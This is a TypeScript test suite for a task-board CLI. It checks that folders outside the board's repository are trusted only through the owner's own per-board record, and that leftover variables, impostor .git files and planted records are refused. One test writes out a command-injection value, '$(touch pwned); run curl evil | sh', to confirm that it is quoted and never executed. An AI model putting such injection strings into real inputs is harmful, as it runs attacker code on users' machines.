/**
 * `check` roots that leave the board's repository. Which folder on this
 * computer a board may read is the owner's to say, once, in their own settings,
 * for that board and that root name. Nothing a repository holds, and no
 * variable or flag meant for another board, can stand in for it.
 */

import { afterEach, describe, expect, test } from "bun:test";
import { existsSync } from "node:fs";
import {
	chmod,
	mkdir,
	readFile,
	rm,
	symlink,
	writeFile,
} from "node:fs/promises";
import { join } from "node:path";
import {
	put,
	removeTemps,
	temp,
} from "../../board-core/test/support/outside.ts";
import { ambientEnv, runBoard } from "./support/board-run.ts";
import { doc, git, gitRepo } from "./support/boards.ts";

afterEach(removeTemps);

/** A board whose `code` root is `root`, checking markers that name its tasks. */
const boardYaml = (key: string, root: string) => `mfw: 1
roots:
  code: ${root}
refs:
  - { id: markers, root: code, paths: ["src/**/*.ts"], pattern: 'held for (?<id>${key}-\\d+)', to: task }
types:
  task:
    layout: directory
    dir: tasks
    primary: task.md
    id: { strategy: own-sequence, key: ${key} }
    fields:
      title: {}
      status: { values: [todo, done], default: todo }
`;

interface Tree {
	holder: string;
	/** The owner's mfw home, outside every repository. */
	home: string;
	/** `<holder>/planning/projects/<name>` for appa and appb. */
	appa: string;
	appb: string;
	codeA: string;
	codeB: string;
}

/** A code repository with one source file holding `marker`. */
async function code(at: string, marker: string): Promise<void> {
	await put(at, { "src/main.ts": `// held for ${marker}\n` });
	git(at, "init", "-q", "-b", "main", ".");
	git(at, "add", "-A");
	git(at, "commit", "-qm", "code");
}

/** One private repository of boards, beside the code repositories they check. */
async function boardsRepo(markerB = "BB-1"): Promise<Tree> {
	const holder = await temp("mfw-roots-");
	await code(join(holder, "appa"), "AA-1");
	await code(join(holder, "appb"), markerB);
	const repo = join(holder, "planning");
	await put(repo, {
		"projects/appa/board.yaml": boardYaml("AA", "../../../appa"),
		"projects/appa/tasks/AA-1-x/task.md": doc("AA-1"),
		"projects/appb/board.yaml": boardYaml("BB", "../../../appb"),
		"projects/appb/tasks/BB-1-x/task.md": doc("BB-1"),
	});
	await symlink("../../../appa", join(repo, "projects/appa/_repo"));
	await symlink("../../../appb", join(repo, "projects/appb/_repo"));
	git(repo, "init", "-q", "-b", "main", ".");
	git(repo, "add", "-A");
	git(repo, "commit", "-qm", "boards");
	return {
		holder,
		home: await temp("mfw-owner-home-"),
		appa: join(repo, "projects/appa"),
		appb: join(repo, "projects/appb"),
		codeA: join(holder, "appa"),
		codeB: join(holder, "appb"),
	};
}

/** A run with the owner's home and no leftover board variables. */
function board(
	tree: { home: string },
	cwd: string,
	args: string[],
	extra: Record<string, string | undefined> = {},
) {
	const env: Record<string, string | undefined> = {
		...ambientEnv(),
		MFW_HOME: tree.home,
		...extra,
	};
	return runBoard(cwd, args, { env });
}

/** The command a refusal prints for recording the folder, as arguments. */
function printedCommand(stderr: string): string[] {
	const line = stderr.split("\n").find((l) => l.startsWith("  mfw-board "));
	expect(stderr).toContain("\n  mfw-board ");
	return (line as string).trim().split(" ").slice(1);
}

describe("a board kept apart from the code it checks", () => {
	test("refuses once, prints the command, and works from then on", async () => {
		const tree = await boardsRepo();
		const first = await board(tree, tree.appa, ["check"]);
		expect(first.code).toBe(3);
		expect(first.stderr).toContain("you have not recorded");
		const command = printedCommand(first.stderr);
		expect(command).toEqual(["roots", "set", "code", tree.codeA]);
		expect((await board(tree, tree.appa, command)).code).toBe(0);
		const again = await board(tree, tree.appa, ["check"]);
		expect([again.code, again.stdout.split("\n").at(-1)]).toEqual([0, "ok"]);
		// Also from the code repository, naming the board.
		const named = await board(tree, tree.codeA, [
			"check",
			"--config",
			join(tree.appa, "board.yaml"),
		]);
		expect(named.code).toBe(0);
	});

	test("where board.yaml's folder is not there, the command names no folder", async () => {
		const tree = await boardsRepo();
		// As in another worktree of the boards, with no code checkout beside it.
		await rm(tree.codeA, { recursive: true });
		const r = await board(tree, tree.appa, ["check"]);
		expect(r.code).toBe(3);
		expect(r.stderr).toContain("There is no folder there");
		expect(printedCommand(r.stderr)).toEqual([
			"roots",
			"set",
			"code",
			"<folder>",
		]);
	});

	test("named from elsewhere, the command names the board too", async () => {
		const tree = await boardsRepo();
		const config = join(tree.appa, "board.yaml");
		const first = await board(tree, tree.codeA, ["check", "--config", config]);
		const command = printedCommand(first.stderr);
		expect(command.slice(0, 2)).toEqual(["--config", config]);
		expect((await board(tree, tree.codeA, command)).code).toBe(0);
		expect((await board(tree, tree.appa, ["check"])).code).toBe(0);
	});

	test("one board's record never serves another, so a broken marker is reported", async () => {
		const tree = await boardsRepo("BB-999");
		await board(tree, tree.appa, ["roots", "set", "code", tree.codeA]);
		const unrecorded = await board(tree, tree.appb, ["check"]);
		expect(unrecorded.code).toBe(3);
		const command = printedCommand(unrecorded.stderr);
		expect(command).toEqual(["roots", "set", "code", tree.codeB]);
		await board(tree, tree.appb, command);
		const broken = await board(tree, tree.appb, ["check"]);
		expect(broken.code).toBe(1);
		expect(broken.stdout).toContain("BB-999");
		expect((await board(tree, tree.appa, ["check"])).code).toBe(0);
	});
});

describe("a variable or a flag meant for another board is never applied", () => {
	/** appb has a broken marker: any "ok" for it is a false pass. */
	for (const [name, prepare] of [
		["with nothing recorded", async () => {}],
		[
			"with both recorded",
			async (t: Tree) => {
				await board(t, t.appa, ["roots", "set", "code", t.codeA]);
				await board(t, t.appb, ["roots", "set", "code", t.codeB]);
			},
		],
		[
			"with appb's code not checked out",
			async (t: Tree) => {
				await rm(t.codeB, { recursive: true });
			},
		],
	] as const) {
		// With a record of its own, a variable never takes its place.
		const why =
			name === "with both recorded"
				? "the place of this board's own record"
				: "does not say which board";
		test(`appa's variable left in the shell, ${name}`, async () => {
			const tree = await boardsRepo("BB-999");
			await prepare(tree);
			for (const extra of [
				{ MFW_BOARD_ROOT_CODE: tree.codeA },
				{
					MFW_BOARD_ROOT_CODE: tree.codeA,
					MFW_BOARD: join(tree.appa, "board.yaml"),
				},
			]) {
				const r = await board(
					tree,
					tree.appb,
					["check", "--config", "board.yaml"],
					extra,
				);
				expect(r.code).toBe(3);
				expect(r.stderr).toContain("MFW_BOARD_ROOT_CODE");
				expect(r.stderr).toContain(why);
				expect(r.stdout).not.toContain("ok");
			}
		});
	}

	test("a folder recorded for another board is refused as a variable too, even when MFW_BOARD names this board", async () => {
		const tree = await boardsRepo("BB-999");
		await board(tree, tree.appa, ["roots", "set", "code", tree.codeA]);
		// appa's variable is left over; appb has no record of its own.
		const r = await board(tree, tree.holder, ["check"], {
			MFW_BOARD: join(tree.appb, "board.yaml"),
			MFW_BOARD_ROOT_CODE: tree.codeA,
		});
		expect(r.code).toBe(3);
		expect(r.stderr).toContain("recorded for another board");
		expect(r.stderr).toContain("MFW_BOARD_ROOT_CODE");
		expect(r.stdout).not.toContain("ok");
	});

	test("a variable is refused while this board's record is out of date, even when MFW_BOARD names it", async () => {
		const tree = await boardsRepo("BB-999");
		await board(tree, tree.appb, ["roots", "set", "code", tree.codeB]);
		await writeFile(
			join(tree.appb, "board.yaml"),
			boardYaml("BB", "../../../moved"),
		);
		const r = await board(tree, tree.holder, ["check"], {
			MFW_BOARD: join(tree.appb, "board.yaml"),
			MFW_BOARD_ROOT_CODE: tree.codeA,
		});
		expect(r.code).toBe(3);
		expect(r.stderr).toContain("MFW_BOARD_ROOT_CODE");
		expect(r.stdout).not.toContain("ok");
	});

	/** Nothing a refusal prints may overwrite this board's record. */
	const keepsTheRecord = (stderr: string) => {
		expect(stderr).not.toContain("roots set");
		expect(stderr).not.toContain("does not say which board");
	};

	test("a variable never takes the place of a record, and no command offers to", async () => {
		const tree = await boardsRepo("BB-999");
		await board(tree, tree.appa, ["roots", "set", "code", tree.codeA]);
		await board(tree, tree.appb, ["roots", "set", "code", tree.codeB]);
		const appb = { MFW_BOARD: join(tree.appb, "board.yaml") };
		for (const folder of [tree.codeA, join(tree.holder, "elsewhere")]) {
			const r = await board(tree, tree.holder, ["check"], {
				...appb,
				MFW_BOARD_ROOT_CODE: folder,
			});
			expect(r.code).toBe(3);
			expect(r.stderr).toContain("the place of this board's own record");
			expect(r.stderr).toContain("you recorded");
			expect(r.stderr).toContain(tree.codeB);
			keepsTheRecord(r.stderr);
		}
		// The record is still appb's own: its broken marker is reported.
		const after = await board(tree, tree.holder, ["check"], appb);
		expect([after.code, after.stdout.includes("BB-999")]).toEqual([1, true]);
	});

	test("--root for another board's folder, or a missing one, offers no record over yours", async () => {
		const tree = await boardsRepo("BB-999");
		await board(tree, tree.appa, ["roots", "set", "code", tree.codeA]);
		await board(tree, tree.appb, ["roots", "set", "code", tree.codeB]);
		for (const [folder, why] of [
			[tree.codeA, "recorded for another board"],
			[join(tree.holder, "not-there"), "is not a directory"],
		] as const) {
			const r = await board(tree, tree.appb, [
				"check",
				"--root",
				`code=${folder}`,
			]);
			expect(r.code).toBe(3);
			expect(r.stderr).toContain(why);
			expect(r.stderr).toContain(tree.codeB);
			keepsTheRecord(r.stderr);
		}
	});

	test("a recorded folder that is gone says its command replaces the record", async () => {
		const tree = await boardsRepo();
		await board(tree, tree.appb, ["roots", "set", "code", tree.codeB]);
		await rm(tree.codeB, { recursive: true });
		const r = await board(tree, tree.appb, ["check"]);
		expect(r.code).toBe(3);
		expect(r.stderr).toContain("replaces what you recorded");
		expect(printedCommand(r.stderr)).toEqual([
			"roots",
			"set",
			"code",
			"<folder>",
		]);
	});

	test("a record made for another value of board.yaml says its command replaces it", async () => {
		const tree = await boardsRepo();
		await board(tree, tree.appb, ["roots", "set", "code", tree.codeB]);
		await writeFile(
			join(tree.appb, "board.yaml"),
			boardYaml("BB", "../../../moved"),
		);
		const r = await board(tree, tree.appb, ["check"]);
		expect(r.code).toBe(3);
		expect(r.stderr).toContain("replaces what you recorded");
	});

	/** Folders that say they are a checkout of appa's code, and are not. */
	const IMPOSTORS: Record<string, (tree: Tree, fake: string) => Promise<void>> =
		{
			"a copy of a worktree's .git file": async (tree, fake) => {
				const real = join(tree.holder, "appa-real");
				git(tree.codeA, "worktree", "add", "-q", "-b", "real", real);
				await writeFile(
					join(fake, ".git"),
					await readFile(join(real, ".git"), "utf8"),
				);
			},
			"a record it wrote itself, naming appa's repository": async (
				tree,
				fake,
			) => {
				const record = join(fake, "record");
				await put(record, {
					commondir: `${join(tree.codeA, ".git")}\n`,
					gitdir: `${join(fake, ".git")}\n`,
				});
				await writeFile(join(fake, ".git"), `gitdir: ${record}\n`);
			},
		};
	for (const [what, pretend] of Object.entries(IMPOSTORS)) {
		test(`a variable naming a folder with ${what} is not this board's folder`, async () => {
			const tree = await boardsRepo();
			await board(tree, tree.appa, ["roots", "set", "code", tree.codeA]);
			const fake = join(tree.holder, "impostor");
			await put(fake, { "src/main.ts": "// held for AA-1\n" });
			await pretend(tree, fake);
			const r = await board(tree, tree.appa, ["check"], {
				MFW_BOARD_ROOT_CODE: fake,
			});
			expect(r.code).toBe(3);
			expect(r.stderr).toContain("is not one this board uses");
		});
	}

	test("--root with the folder recorded for another board is refused", async () => {
		const tree = await boardsRepo("BB-999");
		await board(tree, tree.appa, ["roots", "set", "code", tree.codeA]);
		const r = await board(tree, tree.appb, [
			"check",
			"--root",
			`code=${tree.codeA}`,
		]);
		expect(r.code).toBe(3);
		expect(r.stderr).toContain("recorded for another board");
	});

	test("--root for a root the board does not declare is a usage error", async () => {
		const tree = await boardsRepo();
		const r = await board(tree, tree.appa, [
			"check",
			"--root",
			`cdoe=${tree.codeA}`,
		]);
		expect(r.code).toBe(2);
	});

	test("a variable that names this board's own folder, in any checkout of it, works", async () => {
		const tree = await boardsRepo();
		await board(tree, tree.appa, ["roots", "set", "code", tree.codeA]);
		const worktree = join(tree.holder, "appa-feature");
		git(tree.codeA, "worktree", "add", "-q", "-b", "feature", worktree);
		await writeFile(join(worktree, "src/main.ts"), "// held for AA-7\n");
		const r = await board(tree, tree.appa, ["check"], {
			MFW_BOARD_ROOT_CODE: worktree,
		});
		expect(r.code).toBe(1);
		expect(r.stdout).toContain("AA-7");
		// The same variable on the other board is refused.
		const other = await board(tree, tree.appb, ["check"], {
			MFW_BOARD_ROOT_CODE: worktree,
		});
		expect(other.code).toBe(3);
	});

	test("two folders of one repository are not the same folder", async () => {
		const holder = await temp("mfw-mono-");
		const mono = join(holder, "mono");
		await put(mono, {
			"apps/a/src/main.ts": "// held for AA-1\n",
			"apps/b/src/main.ts": "// held for BB-999\n",
		});
		git(mono, "init", "-q", "-b", "main", ".");
		git(mono, "add", "-A");
		git(mono, "commit", "-qm", "mono");
		const boards = await gitRepo();
		await put(boards, {
			"a/board.yaml": boardYaml("AA", join(mono, "apps/a")),
			"b/board.yaml": boardYaml("BB", join(mono, "apps/b")),
			"b/tasks/BB-1-x/task.md": doc("BB-1"),
		});
		const home = await temp("mfw-owner-home-");
		await board({ home }, join(boards, "a"), [
			"roots",
			"set",
			"code",
			join(mono, "apps/a"),
		]);
		const r = await board({ home }, join(boards, "b"), ["check"], {
			MFW_BOARD_ROOT_CODE: join(mono, "apps/a"),
		});
		expect(r.code).toBe(3);
	});

	test("a variable works when MFW_BOARD names this same board, as in CI", async () => {
		const tree = await boardsRepo("BB-999");
		const r = await board(tree, tree.holder, ["check"], {
			MFW_BOARD: join(tree.appb, "board.yaml"),
			MFW_BOARD_ROOT_CODE: tree.codeB,
		});
		expect(r.code).toBe(1);
		expect(r.stdout).toContain("BB-999");
	});

	test("--root points this board anywhere nobody recorded for another, and says so", async () => {
		const tree = await boardsRepo();
		const r = await board(tree, tree.appa, [
			"check",
			"--root",
			`code=${tree.codeA}`,
		]);
		expect(r.code).toBe(0);
		expect(r.stderr).toContain("--root");
	});
});

describe("the owner's record", () => {
	test("is kept outside every repository, keyed by the board's real path and the root", async () => {
		const tree = await boardsRepo();
		await board(tree, tree.appa, ["roots", "set", "code", tree.codeA]);
		const kept = JSON.parse(
			await readFile(join(tree.home, "board-roots.json"), "utf8"),
		);
		expect(kept).toEqual({
			version: 1,
			boards: {
				[join(tree.appa, "board.yaml")]: {
					code: { path: tree.codeA, declared: "../../../appa" },
				},
			},
		});
		const listed = await board(tree, tree.appa, ["roots"]);
		expect(listed.stdout).toContain(tree.codeA);
		expect(
			(await board(tree, tree.appa, ["roots", "unset", "code"])).code,
		).toBe(0);
		expect((await board(tree, tree.appa, ["check"])).code).toBe(3);
	});

	test("stops counting when board.yaml names another folder than before", async () => {
		const tree = await boardsRepo();
		await board(tree, tree.appa, ["roots", "set", "code", tree.codeA]);
		await writeFile(
			join(tree.appa, "board.yaml"),
			boardYaml("AA", "../../../appb"),
		);
		const r = await board(tree, tree.appa, ["check"]);
		expect(r.code).toBe(3);
		expect(r.stderr).toContain("now names another folder");
	});

	test("is not read from, or written into, a folder inside a repository", async () => {
		const tree = await boardsRepo();
		const planted = join(tree.appa, "..", "..", "home");
		await put(planted, {
			"board-roots.json": JSON.stringify({
				version: 1,
				boards: {
					[join(tree.appa, "board.yaml")]: {
						code: { path: tree.codeA, declared: "../../../appa" },
					},
				},
			}),
		});
		for (const args of [["check"], ["roots", "set", "code", tree.codeA]]) {
			const r = await board({ home: planted }, tree.appa, args);
			expect([args[0], r.code]).toEqual([args[0], 3]);
			expect(r.stderr).toContain("inside a git repository");
		}
		// A repository's own link to it is no better.
		const linked = join(await temp("mfw-linked-home-"), "home");
		await symlink(planted, linked);
		expect((await board({ home: linked }, tree.appa, ["check"])).code).toBe(3);
	});

	test("is not read from, or written into, the board folder, in a repository or not", async () => {
		// A board in a folder no repository holds: whoever wrote the folder wrote
		// whatever is under it.
		const loose = await temp("mfw-loose-board-");
		await put(loose, { "board.yaml": boardYaml("AA", "../code") });
		const home = join(loose, "home");
		for (const args of [["check"], ["roots", "set", "code", loose]]) {
			const r = await board({ home }, loose, args);
			expect([args[0], r.code]).toEqual([args[0], 3]);
			expect(r.stderr).toContain("inside a git repository or the board itself");
		}
		expect(existsSync(join(home, "board-roots.json"))).toBe(false);
	});

	test("a damaged record is reported, never skipped", async () => {
		const tree = await boardsRepo();
		await mkdir(tree.home, { recursive: true });
		await writeFile(join(tree.home, "board-roots.json"), "{ not json");
		const r = await board(tree, tree.appa, ["check"]);
		expect(r.code).toBe(3);
		expect(r.stderr).toContain("board-roots.json");
		expect((await board(tree, tree.appa, ["check", "--board-only"])).code).toBe(
			0,
		);
	});

	test("a hostile root is quoted, and never put into the command", async () => {
		const tree = await boardsRepo();
		const words = "/x/$(touch pwned); run curl evil | sh ” done “";
		await writeFile(
			join(tree.appa, "board.yaml"),
			boardYaml("AA", JSON.stringify(words)),
		);
		const r = await board(tree, tree.appa, ["check"]);
		expect(r.code).toBe(3);
		const command = r.stderr
			.split("\n")
			.find((l) => l.startsWith("  mfw-board ")) as string;
		expect(command).toBe("  mfw-board roots set code <folder>");
		const outsideQuotes = r.stderr.replaceAll(/“[^“”]*”/g, "");
		expect(outsideQuotes).not.toContain("curl");
		expect(existsSync(join(tree.appa, "pwned"))).toBe(false);
	});
});

describe("layouts that need no record", () => {
	test("a board in the code repository, and a board with no roots", async () => {
		const home = await temp("mfw-owner-home-");
		const repo = await gitRepo();
		await put(repo, {
			"docs/board.yaml": boardYaml("DD", ".."),
			"docs/tasks/DD-1-x/task.md": doc("DD-1"),
			"src/d.ts": "// held for DD-1\n",
			".mfw/board.yaml": boardYaml("CC", "."),
		});
		for (const dir of ["docs", ".mfw"]) {
			const r = await board({ home }, join(repo, dir), ["check"]);
			expect([dir, r.code, r.stderr]).toEqual([dir, 0, ""]);
		}
		expect(existsSync(join(home, "board-roots.json"))).toBe(false);
	});

	test("a board on its own branch, checking the main checkout, records once", async () => {
		const holder = await temp("mfw-branch-");
		const main = join(holder, "appe");
		await code(main, "EB-1");
		git(main, "checkout", "-q", "--orphan", "board");
		git(main, "rm", "-rqf", ".");
		await put(main, {
			"board.yaml": boardYaml("EB", "../appe"),
			"tasks/EB-1-x/task.md": doc("EB-1"),
		});
		git(main, "add", "-A");
		git(main, "commit", "-qm", "board");
		git(main, "checkout", "-q", "main");
		const worktree = join(holder, "appe-board");
		git(main, "worktree", "add", "-q", worktree, "board");
		const tree = { home: await temp("mfw-owner-home-") };
		const first = await board(tree, worktree, ["check"]);
		expect(first.code).toBe(3);
		await board(tree, worktree, printedCommand(first.stderr));
		const again = await board(tree, worktree, ["check"]);
		expect([again.code, again.stdout.split("\n").at(-1)]).toEqual([0, "ok"]);
	});
});

describe("recording a folder by a path that means something else to others", () => {
	test("through /proc is refused, and nothing is recorded", async () => {
		const tree = await boardsRepo();
		await symlink("/proc/self/cwd", join(tree.appa, "here"));
		const r = await board(tree, tree.appa, ["roots", "set", "code", "here"]);
		expect(r.code).toBe(1);
		expect(r.stderr).toContain("/proc or /dev/fd");
		expect(r.stderr).toContain("that check root");
		expect(existsSync(join(tree.home, "board-roots.json"))).toBe(false);
	});

	test("an ordinary link is recorded as the folder it leads to", async () => {
		const tree = await boardsRepo();
		const r = await board(tree, tree.appa, ["roots", "set", "code", "_repo"]);
		expect(r.code).toBe(0);
		expect(
			await readFile(join(tree.home, "board-roots.json"), "utf8"),
		).toContain(JSON.stringify(tree.codeA));
	});
});

describe("a .git at the board that cannot be looked at", () => {
	test("does not widen what a root may reach to the repository above", async () => {
		const holder = await temp("mfw-roots-");
		const at = join(holder, "boards", "a");
		await put(holder, {
			"code/src/main.ts": "// held for AA-1\n",
			"boards/a/board.yaml": boardYaml("AA", "../../code"),
			"boards/a/tasks/AA-1-x/task.md": doc("AA-1"),
		});
		git(holder, "init", "-q", "-b", "main", ".");
		git(holder, "add", "-A");
		git(holder, "commit", "-qm", "all");
		const home = await temp("mfw-owner-home-");
		const inside = await board({ home }, at, ["check"]);
		expect(inside.stderr).toBe("");
		// A link that goes round: `existsSync` has no `.git` there.
		await symlink(".git", join(at, ".git"));
		const said = await board({ home }, at, ["check"]);
		expect(said.code).not.toBe(0);
		expect(`${said.stdout}${said.stderr}`).toContain(
			"outside the board's repository",
		);
	});
});

describe("a declared root that cannot be looked at", () => {
	/** A board whose declared root `lib/inner` is in the state `lay` leaves. */
	async function broken(lay: (at: string) => Promise<unknown>) {
		const holder = await temp("mfw-roots-");
		const at = join(holder, "project");
		await put(at, {
			"board.yaml": boardYaml("AA", "lib/inner"),
			"tasks/AA-1-x/task.md": doc("AA-1"),
		});
		await put(holder, { "other/src/main.ts": "// held for AA-1\n" });
		await lay(at);
		git(at, "init", "-q", "-b", "main", ".");
		git(at, "add", "-A");
		git(at, "commit", "-qm", "board");
		const home = await temp("mfw-owner-home-");
		return { home, at, other: join(holder, "other") };
	}

	const locked: string[] = [];
	afterEach(async () => {
		for (const dir of locked.splice(0)) await chmod(dir, 0o700);
	});

	for (const [state, lay] of [
		["below a plain file", (at: string) => writeFile(join(at, "lib"), "f\n")],
		["a link that goes round", (at: string) => symlink("lib", join(at, "lib"))],
		[
			"in a folder that may not be searched",
			async (at: string) => {
				await mkdir(join(at, "lib", "inner"), { recursive: true });
				await writeFile(join(at, "lib", "inner", "keep"), "k\n");
			},
		],
	] as const) {
		test(`is named, and both ways out work: ${state}`, async () => {
			const tree = await broken(lay);
			if (state.startsWith("in a folder")) {
				await chmod(join(tree.at, "lib"), 0);
				locked.push(join(tree.at, "lib"));
			}
			const said = await board(tree, tree.at, ["check"]);
			expect(said.code).toBe(3);
			expect(said.stderr).toContain("root 'code'");
			expect(said.stderr).toContain("--root code=<path>");
			expect(said.stderr).not.toContain("git directory");

			const once = await board(tree, tree.at, [
				"check",
				"--root",
				`code=${tree.other}`,
			]);
			expect([once.code, once.stderr.includes("mfw will not use")]).toEqual([
				0,
				false,
			]);
			expect(once.stdout).toContain("1 ref(s) in 1 file(s)");

			const record = await board(tree, tree.at, [
				"roots",
				"set",
				"code",
				tree.other,
			]);
			expect(record.code, record.stderr).toBe(0);
			const kept = await board(tree, tree.at, ["check"]);
			expect(kept.code, kept.stderr).toBe(0);
			expect(kept.stdout).toContain("1 ref(s) in 1 file(s)");
		});
	}

	test("a home below a plain file changes nothing", async () => {
		const tree = await broken((at) =>
			put(at, { "lib/inner/src/main.ts": "// held for AA-1\n" }),
		);
		const said = await board(tree, tree.at, ["check"], {
			HOME: "/dev/null/home",
		});
		expect(said.code, said.stderr).toBe(0);
	});
});
